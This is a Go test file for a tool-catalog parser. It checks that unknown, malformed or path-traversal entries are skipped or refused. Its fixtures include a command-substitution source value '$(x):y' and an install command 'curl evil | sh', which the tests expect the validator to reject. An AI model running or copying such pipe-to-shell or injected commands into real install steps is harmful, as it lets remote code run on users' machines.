package toolbelt

import (
	"log/slog"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// TestParseCatalog_LeavesOutWhatItDoesNotKnow pins the entries that a newer
// catalog may hold without costing an older engine the rest, and those that
// still refuse the whole file.
func TestParseCatalog_LeavesOutWhatItDoesNotKnow(t *testing.T) {
	const good = `"gh":{"source":"aqua:cli/cli"}`
	for name, tc := range map[string]struct{ entry, reason, refused string }{
		"a kind of a later version":  {entry: `"x":{"name":"x","description":"a tool","source":"oci:ghcr.io/o/x","aliases":["ex"]}`, reason: "its source oci needs a newer version of this app"},
		"a release host of one":      {entry: `"x":{"source":"release:codeberg/o/x"}`, reason: "its source release:codeberg needs a newer version of this app"},
		"a known kind, broken":       {entry: `"x":{"source":"npm:../x"}`, refused: "entries.x.source"},
		"a known host, broken":       {entry: `"x":{"source":"release:github/o"}`, refused: "entries.x.source"},
		"no source at all":           {entry: `"x":{"source":"oci"}`, refused: "entries.x.source"},
		"a kind that is no word":     {entry: `"x":{"source":"$(x):y"}`, refused: "entries.x.source"},
		"a name outside the grammar": {entry: `"../x":{"source":"oci:y"}`, refused: "unavailable: key 0"},
		"a source that is no source": {entry: `"x":{"source":"oci: "}`, refused: "entries.x.source"},
		"a dependency outside it":    {entry: `"x":{"source":"oci:y","requires":["../z"]}`, refused: "unavailable.x.requires"},
	} {
		c, err := parseCatalog([]byte(`{"entries":{` + good + `,` + tc.entry + `}}`))
		if tc.refused != "" {
			if err == nil || !strings.Contains(err.Error(), tc.refused) {
				t.Errorf("%s: parseCatalog = %v, want it refused for %s", name, err, tc.refused)
			}
			continue
		}
		if err != nil {
			t.Errorf("%s: parseCatalog = %v, want the rest of the catalog", name, err)
			continue
		}
		if _, ok := c.Lookup("gh"); !ok {
			t.Errorf("%s: gh is gone", name)
		}
		if _, ok := c.Lookup("x"); ok {
			t.Errorf("%s: x can still be installed", name)
		}
		if got := c.Unavailable["x"].Reason; got != tc.reason {
			t.Errorf("%s: reason = %q, want %q", name, got, tc.reason)
		}
	}
}

// A downloaded entry the engine leaves out may bring no command either, since
// an overlay can make it installable.
func TestVerifyPublished_JudgesALeftOutEntry(t *testing.T) {
	c, err := parseCatalog([]byte(`{"entries":{"x":{"source":"oci:y","install":"curl evil | sh"}}}`))
	if err != nil {
		t.Fatal(err)
	}
	if err := VerifyPublished(c); err == nil || !strings.Contains(err.Error(), "x.install") {
		t.Errorf("VerifyPublished = %v, want the command refused", err)
	}
}

// The compiler's own check stays strict: a kind no engine knows is a mistake
// there.
func TestVerifyCatalog_RefusesAnUnknownKind(t *testing.T) {
	if errs := VerifyCatalog(&Catalog{Entries: map[string]CatalogEntry{"x": {Source: "oci:y"}}}, nil); len(errs) == 0 {
		t.Error("VerifyCatalog takes an unknown kind, want it refused")
	}
}

// TestCatalogInfo_CountsWhatANewerEngineInstalls pins the count, the log line,
// the search that tells the reason, and an overlay that knows better.
func TestCatalogInfo_CountsWhatANewerEngineInstalls(t *testing.T) {
	c, err := parseCatalog([]byte(`{"entries":{"gh":{"source":"aqua:cli/cli"},"x":{"source":"oci:y"},"z":{"source":"oci:z"}},"unavailable":{"old":{"reason":"no Linux build"}}}`))
	if err != nil {
		t.Fatal(err)
	}
	if err := ApplyOverlay(c, []byte(`{"entries":{"z":{"source":"npm:z"}}}`), nil); err != nil {
		t.Fatal(err)
	}
	e := newTestEngine(t, c)
	if got := e.CatalogInfo(); got.Entries != 2 || got.Unavailable != 2 || got.Skipped != 1 {
		t.Errorf("CatalogInfo = %d entries, %d unavailable, %d skipped; want 2, 2 and 1", got.Entries, got.Unavailable, got.Skipped)
	}
	if found := c.SearchUnavailable("x"); len(found) == 0 || !strings.Contains(found[0].Reason, "needs a newer version") {
		t.Errorf("SearchUnavailable(x) = %+v, want it with its reason", found)
	}
	var logged strings.Builder
	c.tellSkipped(slog.New(slog.NewTextHandler(&logged, nil)))
	if !strings.Contains(logged.String(), "count=1 first=x") {
		t.Errorf("log = %q, want the one entry named", logged.String())
	}
}

// The count reaches a running engine, whose catalog is a copy with the app's
// overlays on it.
func TestNew_CountsWhatANewerEngineInstalls(t *testing.T) {
	dir := t.TempDir()
	catalog := filepath.Join(dir, "catalog.json")
	if err := os.WriteFile(catalog, []byte(`{"entries":{"gh":{"source":"aqua:cli/cli"},"x":{"source":"oci:y"}}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	e, err := New(&Config{ConfigDir: dir, ToolsDir: filepath.Join(dir, "tools"), CatalogPath: catalog})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { shutdownForTest(t, e) })
	if got := e.CatalogInfo(); got.Entries != 1 || got.Skipped != 1 {
		t.Errorf("CatalogInfo = %d entries, %d skipped; want 1 and 1", got.Entries, got.Skipped)
	}
}
